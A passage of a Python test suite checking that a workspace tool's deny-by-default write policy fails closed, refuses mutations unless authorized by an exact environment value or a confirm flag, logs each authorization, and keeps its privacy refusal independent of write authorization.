            if needle in p.read_text(encoding="utf-8", errors="replace")
        ]

    # -- template + deployment (spec §2.1) --------------------------------------

    def test_work_policy_template_exists_and_carries_directive(self):
        page = REPO_ROOT / "templates" / "policies" / "work.md"
        self.assertTrue(page.is_file(), "templates/policies/work.md missing")
        text = page.read_text(encoding="utf-8")
        self.assertIn("Write Policy: deny", text)
        self.assertIn("ATTIC_ALLOW_WRITE", text)
        self.assertIn("--confirm-write", text)
        # Green-Zone carve-out documented on the page itself (spec §2.6).
        for carve in ("inbox/", "workspace/", "tools/drafts/", ".attic/runtime/"):
            self.assertIn(carve, text)

    def test_fresh_init_deploys_work_policy(self):
        from scripts._workpolicy import parse_work_policy, resolve_work_policy
        from scripts.init_attic import init_workspace

        tmp = tempfile.mkdtemp(prefix="wp-init-")
        self.addCleanup(shutil.rmtree, tmp, ignore_errors=True)
        root = Path(tmp) / "fresh"
        res = init_workspace(root, harness="codex")
        self.assertEqual(res["status"], "OK", res)
        deployed = root / "policies" / "work.md"
        self.assertTrue(deployed.is_file(), "fresh init must deploy policies/work.md")
        spec = parse_work_policy(deployed)
        self.assertIsNone(spec.policy_error)
        self.assertEqual(resolve_work_policy(spec), "deny")

    # -- parser / resolver (boundaries.md-style discipline, spec §2.1) ----------

    def test_parse_valid_directive(self):
        from scripts._workpolicy import parse_work_policy, resolve_work_policy

        root = self._attic(work_policy=False)
        path = self._write_policy_file(root, WORK_DENY_TEXT)
        spec = parse_work_policy(path)
        self.assertIsNone(spec.policy_error)
        self.assertEqual(spec.write_policy, "deny")
        self.assertEqual(resolve_work_policy(spec), "deny")

    def test_missing_file_gate_inactive(self):
        from scripts._workpolicy import (
            authorize_write,
            parse_work_policy,
            resolve_work_policy,
            write_log_fragment,
        )

        root = self._attic(work_policy=False)
        spec = parse_work_policy(root / "policies" / "work.md")
        self.assertIsNone(spec.policy_error)
        self.assertIsNone(resolve_work_policy(spec))
        with mock.patch.dict(os.environ, self._env(None)):
            auth = authorize_write(root, confirm=False)
        self.assertTrue(auth["allowed"])
        self.assertFalse(auth["active"])
        # Inactive gate -> empty fragment (byte-identical results discipline).
        self.assertEqual(write_log_fragment(auth), {})

    def test_missing_directive_fails_closed(self):
        from scripts._workpolicy import parse_work_policy, resolve_work_policy

        root = self._attic(work_policy=False)
        path = self._write_policy_file(
            root, "# Workspace Write Policy\n\nProse only, no directive line.\n"
        )
        spec = parse_work_policy(path)
        self.assertIsNotNone(spec.policy_error, "missing directive must fail closed")
        self.assertEqual(resolve_work_policy(spec), "deny")

    def test_invalid_and_conflicting_directives_fail_closed(self):
        from scripts._workpolicy import parse_work_policy, resolve_work_policy

        root = self._attic(work_policy=False)
        invalid = self._write_policy_file(
            root, "# WP\n\nWrite Policy: maybe\n"
        )
        spec = parse_work_policy(invalid)
        self.assertIsNotNone(spec.policy_error, "invalid value must fail closed")
        self.assertEqual(resolve_work_policy(spec), "deny")

        conflicting = self._write_policy_file(
            root, "# WP\n\nWrite Policy: deny\n\nWrite Policy: deny\n"
        )
        spec2 = parse_work_policy(conflicting)
        self.assertIsNotNone(spec2.policy_error, "duplicate directives must fail closed")
        self.assertEqual(resolve_work_policy(spec2), "deny")

    def test_fenced_directive_ignored_fails_closed(self):
        from scripts._workpolicy import parse_work_policy, resolve_work_policy

        root = self._attic(work_policy=False)
        fenced = self._write_policy_file(
            root, "# WP\n\n```\nWrite Policy: deny\n```\n\nNo live directive.\n"
        )
        spec = parse_work_policy(fenced)
        self.assertIsNotNone(
            spec.policy_error, "fenced directives are comments — file must fail closed"
        )
        self.assertEqual(resolve_work_policy(spec), "deny")

    # -- authorization vocabulary (spec §2.1, Step 17 pattern) -------------------

    def test_env_exact_value_only(self):
        from scripts._workpolicy import authorize_write

        root = self._attic()
        for val in ("TRUE", "yes", "1 ", " 1", "0", "", "1\n", "deny"):
            with self.subTest(env=repr(val)), mock.patch.dict(os.environ, self._env(val)):
                auth = authorize_write(root, confirm=False)
                self.assertFalse(auth["allowed"], f"env {val!r} must NOT authorize")
        with self.subTest(env="'1'"), mock.patch.dict(os.environ, self._env("1")):
            auth = authorize_write(root, confirm=False)
            self.assertTrue(auth["allowed"])
            self.assertEqual(auth["authorization"], "env")

    def test_flag_authorization_and_refusal_payload(self):
        from scripts._workpolicy import authorize_write

        root = self._attic()
        with mock.patch.dict(os.environ, self._env(None)):
            auth = authorize_write(root, confirm=True)
            self.assertTrue(auth["allowed"])
            self.assertEqual(auth["authorization"], "flag")
            denied = authorize_write(root, confirm=False)
            self.assertFalse(denied["allowed"])
            refusal = denied["refusal"]
            self.assertEqual(refusal["status"], "REFUSED_WRITE_POLICY")
            self.assertEqual(refusal["rc"], 1)
            # The refusal names BOTH authorization paths (honest refusal).
            self.assertIn("--confirm-write", refusal["reason"])
            self.assertIn("ATTIC_ALLOW_WRITE", refusal["reason"])

    # -- s3 seam (mechanism pinned now; task_ledger.py wires it in s3) ------------

    def test_s3_seam_scopes(self):
        from scripts._workpolicy import authorize_write

        root = self._attic()
        with mock.patch.dict(os.environ, self._env(None)):
            agent = authorize_write(root, confirm=False, scope="agent-book")
            self.assertTrue(agent["allowed"], "agent book is pre-sanctioned")
            self.assertEqual(agent["authorization"], "pre-sanctioned")
            user_env = authorize_write(root, confirm=False, scope="user-book")
            self.assertFalse(
                user_env["allowed"], "env must NOT authorize user-book writes"
            )
            user_flag = authorize_write(root, confirm=True, scope="user-book")
            self.assertTrue(user_flag["allowed"])
            self.assertEqual(user_flag["authorization"], "flag")
        with mock.patch.dict(os.environ, self._env("1")):
            user_env2 = authorize_write(root, confirm=False, scope="user-book")
            self.assertFalse(
                user_env2["allowed"], "user book stays explicit-flag-only under env"
            )
            general = authorize_write(root, confirm=False)
            self.assertTrue(general["allowed"])
            self.assertEqual(general["authorization"], "env")

    # -- per-mutator CLI gates (spec §2.2 — the enforceable core) -----------------

    def test_record_exp_cli_refusal_zero_mutations_and_logging(self):
        from scripts.record_exp import main as record_main

        root = self._attic()
        argv = [
            "--root", str(root), "--kind", "solution", "--category", "wp",
            "--target", "gate", "--summary", "probe discipline", "--outcome", "refusal verified",
            "--json",
        ]
        before = _snapshot_tree(root)
        with mock.patch.dict(os.environ, self._env(None)):
            rc, out, err = self._run_cli(record_main, argv)
        self.assertEqual(rc, 1, out + err)
        payload = json.loads(out)
        self.assertEqual(payload["status"], "REFUSED_WRITE_POLICY")
        combined = out + err
        self.assertIn("--confirm-write", combined)
        self.assertIn("ATTIC_ALLOW_WRITE", combined)
        self.assertEqual(before, _snapshot_tree(root), "refusal must perform zero mutations")

        with mock.patch.dict(os.environ, self._env(None)):
            rc2, out2, _ = self._run_cli(record_main, argv + ["--confirm-write"])
        self.assertEqual(rc2, 0, out2)
        payload2 = json.loads(out2)
        self.assertEqual(payload2["status"], "OK")
        self.assertTrue(payload2["write_override"])
        self.assertEqual(payload2["write_authorization"], "flag")
        self.assertNotEqual(before, _snapshot_tree(root))

        with mock.patch.dict(os.environ, self._env("1")):
            rc3, out3, _ = self._run_cli(record_main, argv)
        self.assertEqual(rc3, 0, out3)
        payload3 = json.loads(out3)
        self.assertEqual(payload3["write_authorization"], "env")

    def test_curate_promote_cli_refusal_and_report_logging(self):
        from scripts.curate_inbox import main as curate_main

        root = self._attic()
        (root / "tools" / "drafts").mkdir(parents=True, exist_ok=True)
        (root / "tools" / "drafts" / "check_dns.py").write_text(
            "# status: draft\n# purpose: Verify internal dns\nprint('ok')\n",
            encoding="utf-8",
        )
        argv = [
            "promote", "--root", str(root), "--draft", "tools/drafts/check_dns.py",
            "--name", "check_dns.py", "--purpose", "Verify internal dns", "--json",
        ]
        before = _snapshot_tree(root)
        with mock.patch.dict(os.environ, self._env(None)):
            rc, out, err = self._run_cli(curate_main, argv)
        self.assertEqual(rc, 1, out + err)
        self.assertEqual(json.loads(out)["status"], "REFUSED_WRITE_POLICY")
        self.assertEqual(before, _snapshot_tree(root), "refusal must perform zero mutations")

        with mock.patch.dict(os.environ, self._env("1")):
            rc2, out2, _ = self._run_cli(curate_main, argv)
        self.assertEqual(rc2, 0, out2)
        payload2 = json.loads(out2)
        self.assertEqual(payload2["status"], "PROMOTED")
        self.assertTrue(payload2["write_override"])
        self.assertEqual(payload2["write_authorization"], "env")
        reports = self._reports_with_text(root, "write_authorization")
        self.assertTrue(reports, "the curate report must carry the authorization log")

    def test_tune_apply_cli_refusal_and_report_logging(self):
        from scripts.tune_attic import main as tune_main

        root = self._attic()
        (root / "AGENTS.md").write_text("# Attic\n", encoding="utf-8")
        plan = {
            "plan_id": "wp-gate",
            "edits": [
                {"path": "AGENTS.md", "content": "# Attic\n<!-- tuned -->\n"}
            ],
        }
        plan_path = root / ".attic" / "reports" / "wp-plan.json"
        plan_path.parent.mkdir(parents=True, exist_ok=True)
        plan_path.write_text(json.dumps(plan), encoding="utf-8")
        sha = hashlib.sha256(plan_path.read_bytes()).hexdigest()
        argv = [
            "apply", "--root", str(root), "--plan", str(plan_path),
            "--confirm-sha256", sha, "--json",
        ]
        before = _snapshot_tree(root)
        with mock.patch.dict(os.environ, self._env(None)):
            rc, out, err = self._run_cli(tune_main, argv)
        self.assertEqual(rc, 1, out + err)
        self.assertEqual(json.loads(out)["status"], "REFUSED_WRITE_POLICY")
        self.assertEqual(before, _snapshot_tree(root), "refusal must not snapshot or mutate")

        with mock.patch.dict(os.environ, self._env(None)):
            rc2, out2, _ = self._run_cli(tune_main, argv + ["--confirm-write"])
        self.assertEqual(rc2, 0, out2)
        payload2 = json.loads(out2)
        self.assertEqual(payload2["status"], "APPLIED")
        self.assertTrue(payload2["write_override"])
        self.assertEqual(payload2["write_authorization"], "flag")
        self.assertIn("<!-- tuned -->", (root / "AGENTS.md").read_text(encoding="utf-8"))
        reports = self._reports_with_text(root, "write_authorization")
        self.assertTrue(reports, "the apply report must carry the authorization log")

    def test_update_apply_cli_refusal_and_journal_logging(self):
        from scripts.update_attic import main as update_main

        root = self._attic()
        src = self._build_mini_source_repo(root)
        argv = [
            "apply", "--source", str(src), "--target", str(root), "--json",
        ]
        before = _snapshot_tree(root)
        with mock.patch.dict(os.environ, self._env(None)):
            rc, out, err = self._run_cli(update_main, argv)
        self.assertEqual(rc, 1, out + err)
        self.assertEqual(json.loads(out)["status"], "REFUSED_WRITE_POLICY")
        self.assertEqual(before, _snapshot_tree(root), "refusal must perform zero mutations")

        with mock.patch.dict(os.environ, self._env("1")):
            rc2, out2, _ = self._run_cli(update_main, argv)
        self.assertEqual(rc2, 0, out2)
        payload2 = json.loads(out2)
        self.assertNotEqual(payload2["status"], "REFUSED_WRITE_POLICY")
        self.assertTrue(payload2["write_override"])
        self.assertEqual(payload2["write_authorization"], "env")
        reports = self._reports_with_text(root, "write_authorization")
        self.assertTrue(reports, "the update journal/report must carry the authorization log")

    @staticmethod
    def _build_mini_source_repo(base: Path) -> Path:
        src = base / "source_repo"
        shutil.copytree(
            REPO_ROOT / "scripts",
            src / "scripts",
            ignore=shutil.ignore_patterns("__pycache__", "*.pyc"),
        )
        # v1.3 U1 compatibility (disclosed in the Step 49 report): a valid
        # update source is a product package — identity manifest + the full
        # managed-skills inventory (composition floor). The upgrade is
        # pre-fix-neutral (identity was unchecked before U1) and preserves
        # this test's purpose: recall.py stays the single changed file.
        shutil.copytree(
            REPO_ROOT / "skills",
            src / "skills",
            ignore=shutil.ignore_patterns("__pycache__", "*.pyc"),
        )
        shutil.copy2(REPO_ROOT / "plugin.json", src / "plugin.json")
        skill_dir = src / "skills" / "demo-skill"
        skill_dir.mkdir(parents=True, exist_ok=True)
        (skill_dir / "SKILL.md").write_text("# Demo Skill\nInitial v1\n", encoding="utf-8")
        # Make the source differ from the freshly initialized target so the
        # authorized apply produces a real journal (the report surface under
        # test); identical sources short-circuit to UP_TO_DATE without one.
        (src / "scripts" / "recall.py").write_text(
            "# wp-gate demo revision\n", encoding="utf-8"
        )
        return src

    def test_compact_apply_cli_refusal_and_read_only_surfaces_open(self):
        from scripts.compact_memory import main as compact_main

        root = self._attic()
        rows = "\n".join(f"| 2026-12-19 | env | obs-{i} | impact |" for i in range(32))
        (root / "experience" / "observations.md").write_text(
            "# Observations\n\n| Date | Scope | Observation | Impact |\n"
            "| --- | --- | --- | --- |\n" + rows + "\n",
            encoding="utf-8",
        )
        before = _snapshot_tree(root)
        with mock.patch.dict(os.environ, self._env(None)):
            rc, out, err = self._run_cli(compact_main, ["--root", str(root), "--apply", "--json"])
        self.assertEqual(rc, 1, out + err)
        self.assertEqual(json.loads(out)["status"], "REFUSED_WRITE_POLICY")
        self.assertEqual(before, _snapshot_tree(root), "refusal must perform zero mutations")

        # Read-only surfaces stay open under deny (no mutation to gate).
        with mock.patch.dict(os.environ, self._env(None)):
            rc_dry, out_dry, _ = self._run_cli(
                compact_main, ["--root", str(root), "--dry-run", "--json"]
            )
        self.assertEqual(rc_dry, 0, out_dry)
        self.assertIn("needs_compaction", json.loads(out_dry))

        with mock.patch.dict(os.environ, self._env("1")):
            rc2, out2, _ = self._run_cli(compact_main, ["--root", str(root), "--apply", "--json"])
        self.assertEqual(rc2, 0, out2)
        payload2 = json.loads(out2)
        self.assertTrue(payload2["write_override"])
        self.assertEqual(payload2["write_authorization"], "env")
        self.assertNotEqual(before, _snapshot_tree(root))

    def test_triage_promote_cli_refusal_and_pass_through(self):
        from scripts.triage_incident import main as triage_main
        from scripts.triage_incident import open_probe

        root = self._attic()
        # A16 (wave 6): the triage library gate now enforces fail-closed — the
        # SETUP call carries the env authorization (hermetic _env("1"); zero
        # assertion changes; the promote CLI legs below are untouched).
        with mock.patch.dict(os.environ, self._env("1")):
            probe = open_probe(
                root, hypothesis="WP gate probe", discriminator="disc", date_str="2026-12-19"
            )
        self.assertEqual(probe["status"], "OK")
        argv = [
            "promote", "--root", str(root), "--id", "DIAG-001",
            "--fix", "Switch resolver", "--json",
        ]
        before = _snapshot_tree(root)
        with mock.patch.dict(os.environ, self._env(None)):
            rc, out, err = self._run_cli(triage_main, argv)
        self.assertEqual(rc, 1, out + err)
        self.assertEqual(json.loads(out)["status"], "REFUSED_WRITE_POLICY")
        self.assertEqual(before, _snapshot_tree(root), "refusal must perform zero mutations")

        # Authorized -> the gate passes through to the EXISTING evidence
        # discipline (BLOCKED_NO_EVIDENCE), proving the gate is layered,
        # not a replacement for promote's own fail-closed checks.
        with mock.patch.dict(os.environ, self._env(None)):
            rc2, out2, _ = self._run_cli(triage_main, argv + ["--confirm-write"])
        self.assertEqual(rc2, 1, out2)
        self.assertEqual(json.loads(out2)["status"], "BLOCKED_NO_EVIDENCE")

    def test_init_cli_rerun_refusal_fresh_exemption_and_dry_run(self):
        from scripts.init_attic import main as init_main

        root = self._attic()
        before = _snapshot_tree(root)
        with mock.patch.dict(os.environ, self._env(None)):
            rc, out, err = self._run_cli(
                init_main, ["--target", str(root), "--harness", "codex", "--json"]
            )
        self.assertEqual(rc, 1, out + err)
        self.assertEqual(json.loads(out)["status"], "REFUSED_WRITE_POLICY")
        self.assertEqual(
            before, _snapshot_tree(root), "refused re-init must not mutate the workspace"
        )

        # Dry-run (no mutation) stays open under deny.
        with mock.patch.dict(os.environ, self._env(None)):
            rc_dry, out_dry, _ = self._run_cli(
                init_main, ["--target", str(root), "--harness", "codex", "--json", "--dry-run"]
            )
        self.assertEqual(rc_dry, 0, out_dry)
        self.assertNotEqual(json.loads(out_dry)["status"], "REFUSED_WRITE_POLICY")

        with mock.patch.dict(os.environ, self._env(None)):
            rc2, out2, _ = self._run_cli(
                init_main,
                ["--target", str(root), "--harness", "codex", "--json", "--confirm-write"],
            )
        self.assertEqual(rc2, 0, out2)
        payload2 = json.loads(out2)
        self.assertEqual(payload2["status"], "OK")
        self.assertTrue(payload2["write_override"])
        self.assertEqual(payload2["write_authorization"], "flag")

        # UNinitialized target: EXEMPT (init scaffolds the policy itself).
        tmp = tempfile.mkdtemp(prefix="wp-fresh-")
        self.addCleanup(shutil.rmtree, tmp, ignore_errors=True)
        fresh = Path(tmp) / "fresh"
        with mock.patch.dict(os.environ, self._env(None)):
            rc3, out3, _ = self._run_cli(
                init_main, ["--target", str(fresh), "--harness", "codex", "--json"]
            )
        self.assertEqual(rc3, 0, out3)
        self.assertEqual(json.loads(out3)["status"], "OK")
        self.assertTrue(
            (fresh / "policies" / "work.md").is_file(),
            "fresh init deploys the policy (exempt from the gate)",
        )

    # -- orthogonality with the s1 privacy refusal machinery ----------------------

    def test_orthogonality_privacy_refusal_still_fires(self):
        from scripts.record_exp import main as record_main

        root = self._attic()
        # Split-concatenated PRIVATE_PII fixture (scan-safety discipline).
        pii = "адрес: ул. " + "Центр" + "альная, д. " + "7, кв. " + "12"
        argv = [
            "--root", str(root), "--kind", "observation", "--category", "pii",
            "--target", "gate", "--summary", pii, "--outcome", "must refuse",
            "--json",
        ]
        # Write-authorized session: privacy refusal STILL fires (no bypass).
        with mock.patch.dict(os.environ, self._env(None)):
            rc, out, _ = self._run_cli(record_main, argv + ["--confirm-write"])
        self.assertEqual(rc, 1, out)
        self.assertEqual(json.loads(out)["status"], "PRIVACY_REFUSAL")
        # Unauthorized session with clean content: the WRITE gate fires instead.
        clean = [
            "--root", str(root), "--kind", "observation", "--category", "clean",
            "--target", "gate", "--summary", "no personal data here",
            "--outcome", "write gate fires", "--json",
        ]
        with mock.patch.dict(os.environ, self._env(None)):
            rc2, out2, _ = self._run_cli(record_main, clean)
        self.assertEqual(rc2, 1, out2)
        self.assertEqual(json.loads(out2)["status"], "REFUSED_WRITE_POLICY")


class TestScopedWriteFlagDefaults(unittest.TestCase):
    """v1.3 Wave B / B2-U2 INFO-1 (packet h-fe9300062ed3): scope-aware
    ``flag_name`` defaults in ``authorize_write``.

    The bare ``--confirm-write`` default was a landmine for scoped callers:
    a scoped refusal must name the flag that ACTUALLY authorizes that scope
    (``--user-book`` for the task ledger, ``--personalization`` for the
    personalization pages — exactly what task_ledger/pref_ledger pass
    explicitly today). Explicit ``flag_name`` passes still win; the general
    scope keeps ``--confirm-write``; consumers passing explicit flag names
    stay byte-unchanged.
    """

    def _deny_root(self) -> Path:
        from scripts.init_attic import init_workspace

        tmp = tempfile.mkdtemp(prefix="info1-")
        self.addCleanup(shutil.rmtree, tmp, ignore_errors=True)
        root = Path(tmp) / "attic"
        res = init_workspace(root, harness="codex")
        self.assertEqual(res["status"], "OK", res)
        (root / "policies" / "work.md").write_text(WORK_DENY_TEXT, encoding="utf-8")
        return root

    def test_scoped_refusals_name_the_scope_flag(self) -> None:
        from scripts._workpolicy import authorize_write

        root = self._deny_root()
        with mock.patch.dict(os.environ, {"ATTIC_ALLOW_WRITE": ""}):
            general = authorize_write(root, confirm=False, scope="general")
            user_book = authorize_write(root, confirm=False, scope="user-book")
            personalization = authorize_write(
                root, confirm=False, scope="personalization-book"
            )
            custom = authorize_write(
                root, confirm=False, scope="user-book", flag_name="--custom-flag"
            )
        for verdict in (general, user_book, personalization, custom):
            self.assertFalse(verdict["allowed"])
            self.assertEqual(verdict["refusal"]["status"], "REFUSED_WRITE_POLICY")
        # general scope keeps the historic flag
        self.assertIn("--confirm-write", general["refusal"]["reason"])
        # scoped refusals name the flag that actually authorizes the scope
        self.assertIn("--user-book", user_book["refusal"]["reason"])
        self.assertNotIn("--confirm-write", user_book["refusal"]["reason"])
        self.assertIn("--personalization", personalization["refusal"]["reason"])
        self.assertNotIn("--confirm-write", personalization["refusal"]["reason"])
        # explicit flag_name always wins
        self.assertIn("--custom-flag", custom["refusal"]["reason"])

    def test_scoped_explicit_flag_matches_consumer_usage(self) -> None:
        # Consumers (task_ledger ``--user-book``, pref_ledger
        # ``--personalization``) pass explicit flag names: their verdicts
        # stay identical to the new scoped defaults; authorized calls pass.
        from scripts._workpolicy import authorize_write

        root = self._deny_root()
        with mock.patch.dict(os.environ, {"ATTIC_ALLOW_WRITE": ""}):
            explicit = authorize_write(
                root, confirm=False, scope="user-book", flag_name="--user-book"
            )
            defaulted = authorize_write(root, confirm=False, scope="user-book")
            allowed = authorize_write(root, confirm=True, scope="user-book")
        self.assertEqual(
            explicit["refusal"]["reason"], defaulted["refusal"]["reason"]
        )
        self.assertTrue(allowed["allowed"])

    def test_agent_book_scope_stays_pre_sanctioned(self) -> None:
        # agent-book is the s3 pre-sanctioned scope: free-write, no flag
        # naming involved (regression pin — INFO-1 must not touch it).
        from scripts._workpolicy import authorize_write

        root = self._deny_root()
        with mock.patch.dict(os.environ, {"ATTIC_ALLOW_WRITE": ""}):
            verdict = authorize_write(root, confirm=False, scope="agent-book")
        self.assertTrue(verdict["allowed"])


if __name__ == "__main__":
    unittest.main()
